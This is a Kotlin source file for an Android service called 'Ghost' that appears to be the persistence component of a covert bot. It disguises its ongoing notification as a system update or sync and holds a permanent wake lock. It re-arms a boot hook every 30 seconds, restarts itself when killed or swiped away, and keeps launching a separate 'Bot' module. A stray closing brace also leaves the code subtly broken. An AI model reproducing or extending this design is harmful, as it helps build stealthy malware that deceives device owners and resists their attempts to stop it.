package com.sys.upd

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.PowerManager

class Ghost : Service() {
    companion object {
        private const val ID = 1
        @Volatile var self: Ghost? = null

        fun up(c: Context): Boolean = runCatching {
            val i = Intent(c, Ghost::class.java)
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i) else c.startService(i)
            true
        }.getOrDefault(false)
        }
    }

    private var lock: PowerManager.WakeLock? = null
    private var watch: HandlerThread? = null

    override fun onBind(i: Intent?): IBinder? = null

    private fun notif(): Notification {
        val b = if (Build.VERSION.SDK_INT >= 26) Notification.Builder(this, "sys")
                else @Suppress("DEPRECATION") Notification.Builder(this)
        return b.setSmallIcon(R.drawable.ic_notif)
            .setContentTitle("Sinkronisasi").setContentText("Konfigurasi sistem")
            .setOngoing(true).setOnlyAlertOnce(true).build()
    }

    private fun baseType(): Int = when {
        Build.VERSION.SDK_INT >= 34 -> ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
        Build.VERSION.SDK_INT >= 29 -> ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
        else -> 0
    }

    private fun push(t: Int) {
        if (Build.VERSION.SDK_INT >= 29) startForeground(ID, notif(), t)
        else startForeground(ID, notif())
    }

    private fun safe(t: Int) {
        runCatching { push(t) }.onFailure {
            runCatching { startForeground(ID, notif()) }
        }
    }

    fun promote(t: Int) = safe(baseType() or t)
    fun demote() = safe(baseType())

    override fun onCreate() {
        super.onCreate()
        self = this
        runCatching { Keep.boot(this) }
        if (Build.VERSION.SDK_INT >= 26) runCatching {
            val ch = NotificationChannel("sys", "System Update", NotificationManager.IMPORTANCE_LOW)
            ch.setShowBadge(false)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
        safe(baseType())
        runCatching {
            lock = (getSystemService(POWER_SERVICE) as PowerManager)
                .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "g")
                .apply { setReferenceCounted(false); acquire() }
        }
        runCatching { Boot.arm(this) }
        runCatching { if (Cfg.ready(this)) Bot.start(this) }
        tick()
    }

    private fun tick() {
        val t = HandlerThread("w").apply { start() }
        watch = t
        val h = Handler(t.looper)
        h.post(object : Runnable {
            override fun run() {
                runCatching {
                    if (Cfg.ready(this@Ghost) && Cfg.want(this@Ghost) && !Bot.running)
                        Bot.start(this@Ghost)
                }
                runCatching { Boot.arm(this@Ghost) }
                h.postDelayed(this, 30_000)
            }
        })
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int): Int {
        runCatching { if (Cfg.ready(this) && !Bot.paused) Bot.start(this) }
        runCatching { Boot.arm(this) }
        return START_STICKY
    }

    override fun onTaskRemoved(root: Intent?) {
        runCatching { Keep.revive(this) }
        super.onTaskRemoved(root)
    }

    override fun onDestroy() {
        self = null
        runCatching { lock?.release() }
        runCatching { watch?.quitSafely() }
        super.onDestroy()
        runCatching { Keep.revive(this) }
    }
}
